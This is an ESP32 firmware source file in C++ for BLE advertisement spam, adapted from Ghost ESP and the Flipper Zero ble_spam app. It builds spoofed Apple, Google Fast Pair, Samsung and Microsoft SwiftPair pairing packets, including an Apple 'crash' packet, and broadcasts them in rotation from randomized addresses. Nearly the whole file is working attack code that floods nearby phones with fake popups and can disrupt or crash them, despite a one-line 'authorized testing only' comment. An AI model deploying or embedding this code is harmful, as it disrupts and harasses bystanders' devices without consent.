// BLE advertisement spam, for authorized testing only.
//
// Packet formats, device tables and modes are adapted from Ghost ESP:
//   https://github.com/GhostESP-Revival/GhostESP
//   main/features/ble/ble_spam.c
// Ghost ESP ports the Flipper Zero ble_spam app formats:
//   Apple Continuity    - @Willy-JL, @ECTO-1A, @Spooks4576
//   Google Fast Pair    - @Willy-JL, @Spooks4576
//   Samsung EasySetup   - @Willy-JL, @Spooks4576
//   Microsoft SwiftPair - @Willy-JL, @Spooks4576
// Credit goes to Ghost ESP and those authors. This file drives the ESP32
// Bluedroid raw advertising API instead of NimBLE.

#include "blespam.h"
#include "blelink.h"

#include <Arduino.h>
#include <BLEDevice.h>
#include <esp_gap_ble_api.h>
#include <esp_random.h>
#include <string.h>

#include "radio.h"

namespace {

// --- Apple Continuity device models and actions (from Ghost ESP) -----------
constexpr uint8_t APPLE_CONTINUITY_PP = 0x07;
constexpr uint8_t APPLE_CONTINUITY_NA = 0x0F;

const uint16_t kAppleModels[] = {
    0x0E20,  // AirPods Pro
    0x0A20,  // AirPods Max
    0x0055,  // AirTag
    0x0030,  // Hermes AirTag
    0x0220,  // AirPods
    0x0F20,  // AirPods 2nd Gen
    0x1320,  // AirPods 3rd Gen
    0x1420,  // AirPods Pro 2nd Gen
    0x1020,  // Beats Flex
    0x0620,  // Beats Solo 3
    0x0320,  // Powerbeats 3
    0x0B20,  // Powerbeats Pro
    0x0C20,  // Beats Solo Pro
    0x1120,  // Beats Studio Buds
    0x0520,  // Beats X
    0x0920,  // Beats Studio 3
    0x1720,  // Beats Studio Pro
    0x1220,  // Beats Fit Pro
    0x1620,  // Beats Studio Buds+
};
constexpr uint32_t kAppleModelCount = sizeof(kAppleModels) / sizeof(kAppleModels[0]);

const uint8_t kAppleActions[] = {
    0x13,  // AppleTV AutoFill
    0x24,  // Apple Vision Pro
    0x05,  // Apple Watch
    0x27,  // AppleTV Connecting...
    0x20,  // Join This AppleTV?
    0x19,  // AppleTV Audio Sync
    0x1E,  // AppleTV Color Balance
    0x09,  // Setup New iPhone
    0x2F,  // Sign in to other device
    0x02,  // Transfer Phone Number
    0x0B,  // HomePod Setup
    0x01,  // Setup New AppleTV
    0x06,  // Pair AppleTV
    0x0D,  // HomeKit AppleTV Setup
    0x2B,  // AppleID for AppleTV?
};
constexpr uint32_t kAppleActionCount = sizeof(kAppleActions) / sizeof(kAppleActions[0]);

// --- Google Fast Pair model codes (from Ghost ESP) --------------------------
const uint32_t kFastPairModels[] = {
    0x0001F0, 0x000047, 0x470000, 0x00000A, 0x0A0000, 0x00000B, 0x0B0000, 0x00000D,
    0x000007, 0x070000, 0x000009, 0x090000, 0x000048, 0x001000, 0x00B727, 0x01E5CE,
    0x0200F0, 0x00F7D4, 0xF00002, 0xF00400, 0x1E89A7, 0x0577B1, 0x05A9BC, 0xCD8256,
    0x0000F0, 0xF00000, 0x821F66, 0xF52494, 0x718FA4, 0x92BBBD, 0xD446A7, 0x2D7A23,
    0x038B91, 0x02F637, 0x02D886, 0xF00001, 0xF00201, 0xF00209, 0xF00305, 0xF00E97,
    0x04ACFC, 0x04AA91, 0x04AFB8, 0x05A963, 0x05AA91, 0x05C452, 0x05C95C, 0x0602F0,
    0x0603F0, 0x1E8B18, 0x1E955B, 0x1EC95C, 0x06AE20, 0x06C197, 0x06C95C, 0x06D8FC,
    0x0744B6, 0x07A41C, 0x07C95C, 0x07F426, 0x0102F0, 0x054B2D, 0x0660D7, 0x0103F0,
    0x0903F0, 0x9ADB11, 0x8B66AB, 0xD99CA1, 0x77FF67, 0xAA187F, 0xDCE9EA, 0x87B25F,
    0x1448C9, 0x13B39D, 0x7C6CDB, 0x005EF9, 0xE2106F, 0xB37A62, 0x92ADC9,
};
constexpr uint32_t kFastPairModelCount = sizeof(kFastPairModels) / sizeof(kFastPairModels[0]);

// --- Samsung EasySetup models (from Ghost ESP) ------------------------------
const uint32_t kSamsungBudsModels[] = {
    0xEE7A0C, 0x9D1700, 0x39EA48, 0xA7C62C, 0x850116, 0x3D8F41, 0x3B6D02, 0xAE063C,
    0xB8B905, 0xEAAA17, 0xD30704, 0x9DB006, 0x101F1A, 0x859608, 0x8E4503, 0x2C6740,
    0x3F6718, 0x42C519, 0xAE073A, 0x011716,
};
constexpr uint32_t kSamsungBudsCount = sizeof(kSamsungBudsModels) / sizeof(kSamsungBudsModels[0]);

const uint8_t kSamsungWatchModels[] = {
    0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x11,
    0x12, 0x13, 0x14, 0x15, 0x16, 0x17, 0x18, 0xE4, 0xE5, 0x1B, 0x1C, 0x1D, 0x1E, 0x20,
    0xEC, 0xEF,
};
constexpr uint32_t kSamsungWatchCount = sizeof(kSamsungWatchModels) / sizeof(kSamsungWatchModels[0]);

// --- Microsoft SwiftPair names (from Ghost ESP) ------------------------------
const char* const kSwiftPairNames[] = {
    "AirPods Pro", "Beats Studio 3", "AirPods Max", "T-Deck", "Surface Laptop",
    "Xbox Wireless", "Pixel Buds Pro", "Galaxy Buds3", "Magic Keyboard",
};
constexpr uint32_t kSwiftPairNameCount = sizeof(kSwiftPairNames) / sizeof(kSwiftPairNames[0]);

// --- Packet builders --------------------------------------------------------

/** Apple ProximityPair (type 0x07), 31 bytes, from Ghost ESP. */
size_t buildAppleProximityPair(uint8_t* buf) {
    const uint16_t model = kAppleModels[esp_random() % kAppleModelCount];
    uint8_t prefix;
    if (model == 0x0055 || model == 0x0030) prefix = 0x05;
    else prefix = (esp_random() % 2) ? 0x07 : 0x01;
    const uint8_t color = esp_random() % 16;

    uint8_t i = 0;
    buf[i++] = 30;  // AD length
    buf[i++] = 0xFF;
    buf[i++] = 0x4C;  // Apple
    buf[i++] = 0x00;
    buf[i++] = APPLE_CONTINUITY_PP;
    buf[i++] = 25;
    buf[i++] = prefix;
    buf[i++] = (uint8_t)((model >> 8) & 0xFF);
    buf[i++] = (uint8_t)(model & 0xFF);
    buf[i++] = 0x55;
    buf[i++] = (uint8_t)(((esp_random() % 10) << 4) | (esp_random() % 10));
    buf[i++] = (uint8_t)(((esp_random() % 8) << 4) | (esp_random() % 10));
    buf[i++] = (uint8_t)(esp_random() & 0xFF);
    buf[i++] = color;
    buf[i++] = 0x00;
    esp_fill_random(&buf[i], 16);
    i += 16;
    return i;
}

/** Apple NearbyAction (type 0x0F), 11 bytes, from Ghost ESP. */
size_t buildAppleNearbyAction(uint8_t* buf) {
    const uint8_t action = kAppleActions[esp_random() % kAppleActionCount];
    uint8_t flags = 0xC0;
    if (action == 0x20 && (esp_random() % 2)) flags--;
    if (action == 0x09 && (esp_random() % 2)) flags = 0x40;

    uint8_t i = 0;
    buf[i++] = 10;
    buf[i++] = 0xFF;
    buf[i++] = 0x4C;
    buf[i++] = 0x00;
    buf[i++] = APPLE_CONTINUITY_NA;
    buf[i++] = 5;
    buf[i++] = flags;
    buf[i++] = action;
    esp_fill_random(&buf[i], 3);
    i += 3;
    return i;
}

/** Apple "crash" packet (NearbyAction plus NearbyInfo junk), 17 bytes, from Ghost ESP. */
size_t buildAppleCrash(uint8_t* buf) {
    const uint8_t action = kAppleActions[esp_random() % kAppleActionCount];
    uint8_t flags = 0xC0;
    if (action == 0x20 && (esp_random() % 2)) flags--;
    if (action == 0x09 && (esp_random() % 2)) flags = 0x40;

    uint8_t i = 0;
    buf[i++] = 16;
    buf[i++] = 0xFF;
    buf[i++] = 0x4C;
    buf[i++] = 0x00;
    buf[i++] = APPLE_CONTINUITY_NA;
    buf[i++] = 5;
    buf[i++] = flags;
    buf[i++] = action;
    esp_fill_random(&buf[i], 3);
    i += 3;
    buf[i++] = 0x00;
    buf[i++] = 0x00;
    buf[i++] = 0x10;
    esp_fill_random(&buf[i], 3);
    i += 3;
    return i;
}

size_t buildApple(uint8_t* buf) {
    switch (esp_random() % 3) {
        case 0: return buildAppleProximityPair(buf);
        case 1: return buildAppleNearbyAction(buf);
        default: return buildAppleCrash(buf);
    }
}

/** Google Fast Pair, 14 bytes, from Ghost ESP. */
size_t buildFastPair(uint8_t* buf) {
    const uint32_t model = kFastPairModels[esp_random() % kFastPairModelCount];
    uint8_t i = 0;
    buf[i++] = 3;     // 16-bit service UUID list
    buf[i++] = 0x03;
    buf[i++] = 0x2C;
    buf[i++] = 0xFE;
    buf[i++] = 6;     // service data, UUID 0xFE2C
    buf[i++] = 0x16;
    buf[i++] = 0x2C;
    buf[i++] = 0xFE;
    buf[i++] = (uint8_t)((model >> 16) & 0xFF);
    buf[i++] = (uint8_t)((model >> 8) & 0xFF);
    buf[i++] = (uint8_t)(model & 0xFF);
    buf[i++] = 2;     // Tx power
    buf[i++] = 0x0A;
    buf[i++] = (uint8_t)((esp_random() % 120) - 100);
    return i;
}

/** Samsung Buds EasySetup, 28 bytes, from Ghost ESP. */
size_t buildSamsungBuds(uint8_t* buf) {
    const uint32_t model = kSamsungBudsModels[esp_random() % kSamsungBudsCount];
    uint8_t i = 0;
    buf[i++] = 27;
    buf[i++] = 0xFF;
    buf[i++] = 0x75;  // Samsung
    buf[i++] = 0x00;
    buf[i++] = 0x42;
    buf[i++] = 0x09;
    buf[i++] = 0x81;
    buf[i++] = 0x02;
    buf[i++] = 0x14;
    buf[i++] = 0x15;
    buf[i++] = 0x03;
    buf[i++] = 0x21;
    buf[i++] = 0x01;
    buf[i++] = 0x09;
    buf[i++] = (uint8_t)((model >> 16) & 0xFF);
    buf[i++] = (uint8_t)((model >> 8) & 0xFF);
    buf[i++] = 0x01;
    buf[i++] = (uint8_t)(model & 0xFF);
    buf[i++] = 0x06;
    buf[i++] = 0x3C;
    buf[i++] = 0x94;
    buf[i++] = 0x8E;
    buf[i++] = 0x00;
    buf[i++] = 0x00;
    buf[i++] = 0x00;
    buf[i++] = 0x00;
    buf[i++] = 0xC7;
    buf[i++] = 0x00;
    return i;
}

/** Samsung Watch EasySetup, 15 bytes, from Ghost ESP. */
size_t buildSamsungWatch(uint8_t* buf) {
    const uint8_t model = kSamsungWatchModels[esp_random() % kSamsungWatchCount];
    uint8_t i = 0;
    buf[i++] = 14;
    buf[i++] = 0xFF;
    buf[i++] = 0x75;  // Samsung
    buf[i++] = 0x00;
    buf[i++] = 0x01;
    buf[i++] = 0x00;
    buf[i++] = 0x02;
    buf[i++] = 0x00;
    buf[i++] = 0x01;
    buf[i++] = 0x01;
    buf[i++] = 0xFF;
    buf[i++] = 0x00;
    buf[i++] = 0x00;
    buf[i++] = 0x43;
    buf[i++] = model;
    return i;
}

size_t buildSamsung(uint8_t* buf) {
    return (esp_random() % 2) ? buildSamsungBuds(buf) : buildSamsungWatch(buf);
}

/** Microsoft SwiftPair beacon, from Ghost ESP. Up to 29 bytes with a 21-char name. */
size_t buildSwiftPair(uint8_t* buf) {
    const char* name = kSwiftPairNames[esp_random() % kSwiftPairNameCount];
    size_t nameLen = strlen(name);
    if (nameLen > 21) nameLen = 21;
    uint8_t i = 0;
    buf[i++] = (uint8_t)(6 + nameLen);  // AD length
    buf[i++] = 0xFF;
    buf[i++] = 0x06;  // Microsoft
    buf[i++] = 0x00;
    buf[i++] = 0x03;  // Beacon ID
    buf[i++] = 0x00;  // Sub scenario
    buf[i++] = 0x80;  // Reserved RSSI byte
    memcpy(&buf[i], name, nameLen);
    i += (uint8_t)nameLen;
    return i;
}

// --- Advertiser state machine ---------------------------------------------

volatile bool g_rawDone = false;
volatile uint8_t g_rawStatus = 0xFF;
volatile bool g_startDone = false;
volatile uint8_t g_startStatus = 0xFF;

bool g_hooked = false;
bool g_running = false;
blespam::Mode g_mode = blespam::OFF;
blespam::Mode g_pktMode = blespam::OFF;
uint32_t g_packets = 0;
uint8_t g_phase = 0;  // 0 idle gap, 1 raw data wait, 2 start wait, 3 advertising
uint32_t g_mark = 0;
uint32_t g_advStart = 0;

void gapCb(esp_gap_ble_cb_event_t event, esp_ble_gap_cb_param_t* param) {
    if (param == nullptr) return;
    switch (event) {
        case ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT:
            g_rawStatus = (uint8_t)param->adv_data_raw_cmpl.status;
            g_rawDone = true;
            break;
        case ESP_GAP_BLE_ADV_START_COMPLETE_EVT:
            g_startStatus = (uint8_t)param->adv_start_cmpl.status;
            g_startDone = true;
            break;
        default:
            break;
    }
}

void randomAddress(uint8_t mac[6]) {
    esp_fill_random(mac, 6);
    // A random static address has its top two bits set (first byte here).
    mac[0] |= 0xC0;
    // The random part must not be all zero or all one.
    if ((mac[1] | mac[2] | mac[3] | mac[4] | mac[5]) == 0) mac[1] = 0x01;
}

/** Builds one advertisement for [m]. Apple packets carry no Flags record. */
size_t buildPacket(blespam::Mode m, uint8_t* out) {
    size_t len = 0;
    if (m != blespam::APPLE) {
        out[len++] = 0x02;  // Flags: LE general discoverable, BR/EDR not supported
        out[len++] = 0x01;
        out[len++] = 0x1A;
    }
    uint8_t proto[31];
    size_t n = 0;
    switch (m) {
        case blespam::APPLE: n = buildApple(out); return n;
        case blespam::MICROSOFT: n = buildSwiftPair(proto); break;
        case blespam::SAMSUNG: n = buildSamsung(proto); break;
        case blespam::GOOGLE: n = buildFastPair(proto); break;
        default: n = buildFastPair(proto); break;
    }
    if (len + n > 31) n = 31 - len;
    memcpy(&out[len], proto, n);
    len += n;
    return len;
}

}  // namespace

namespace blespam {

bool start(Mode mode) {
    if (mode <= OFF || mode >= MODE_COUNT) {
        stop();
        return false;
    }
    if (!radio::ensureBle()) return false;
    if (g_running) stop();
    // Re-attach the GAP hook after every BLE re-init.
    BLEDevice::setCustomGapHandler(gapCb);
    g_hooked = true;
    g_mode = mode;
    g_pktMode = mode;
    g_packets = 0;
    g_running = true;
    g_phase = 0;
    g_mark = millis();
    return true;
}

void stop() {
    if (g_running) {
        g_running = false;
        esp_ble_gap_stop_advertising();
    }
    g_mode = OFF;
    g_pktMode = OFF;
    g_phase = 0;
    // Give the advertiser back to the wireless console link.
    blelink::begin();
}

bool isRunning() { return g_running; }
Mode mode() { return g_mode; }
uint32_t packets() { return g_packets; }

const char* modeName(Mode m) {
    switch (m) {
        case APPLE: return "APPLE";
        case MICROSOFT: return "MS";
        case SAMSUNG: return "SAMSUNG";
        case GOOGLE: return "GOOGLE";
        case RANDOM: return "RANDOM";
        default: return "OFF";
    }
}

void poll() {
    if (!g_running) return;
    const uint32_t now = millis();

    if (g_phase == 0) {
        if (now - g_mark < (g_pktMode == APPLE ? 15UL : 20UL)) return;
        blespam::Mode m = g_mode;
        if (m == RANDOM) {
            switch (esp_random() % 4) {
                case 0: m = APPLE; break;
                case 1: m = MICROSOFT; break;
                case 2: m = SAMSUNG; break;
                default: m = GOOGLE; break;
            }
        }
        g_pktMode = m;

        if (m != APPLE) {
            uint8_t mac[6];
            randomAddress(mac);
            esp_ble_gap_set_rand_addr(mac);
        }

        uint8_t adv[31];
        memset(adv, 0, sizeof adv);
        const size_t len = buildPacket(m, adv);
        if (len == 0) {
            g_mark = now;
            return;
        }
        g_rawDone = false;
        g_rawStatus = 0xFF;
        if (esp_ble_gap_config_adv_data_raw(adv, (uint32_t)len) == ESP_OK) {
            g_phase = 1;
            g_mark = now;
        } else {
            g_mark = now;
        }
        return;
    }

    if (g_phase == 1) {
        if (!g_rawDone) {
            if (now - g_mark > 400UL) {
                g_phase = 0;
                g_mark = now;
            }
            return;
        }
        if (g_rawStatus != 0) {
            g_phase = 0;
            g_mark = now;
            return;
        }
        esp_ble_adv_params_t params;
        memset(&params, 0, sizeof params);
        params.adv_int_min = 0x20;  // 20 ms
        params.adv_int_max = 0x28;  // 25 ms
        params.adv_type = ADV_TYPE_NONCONN_IND;
        params.own_addr_type = (g_pktMode == APPLE) ? BLE_ADDR_TYPE_PUBLIC : BLE_ADDR_TYPE_RANDOM;
        params.channel_map = ADV_CHNL_ALL;
        params.adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY;
        g_startDone = false;
        g_startStatus = 0xFF;
        if (esp_ble_gap_start_advertising(&params) == ESP_OK) {
            g_phase = 2;
            g_mark = now;
        } else {
            g_phase = 0;
            g_mark = now;
        }
        return;
    }

    if (g_phase == 2) {
        if (!g_startDone) {
            if (now - g_mark > 400UL) {
                esp_ble_gap_stop_advertising();
                g_phase = 0;
                g_mark = now;
            }
            return;
        }
        if (g_startStatus != 0) {
            g_phase = 0;
            g_mark = now;
            return;
        }
        g_advStart = now;
        g_packets++;
        g_phase = 3;
        return;
    }

    // g_phase == 3: advertisement on air for a short window, then rotate.
    const uint32_t window = (g_pktMode == APPLE ? 200UL : 80UL) + (esp_random() % 40);
    if (now - g_advStart >= window) {
        esp_ble_gap_stop_advertising();
        g_phase = 0;
        g_mark = now;
    }
}

}  // namespace blespam
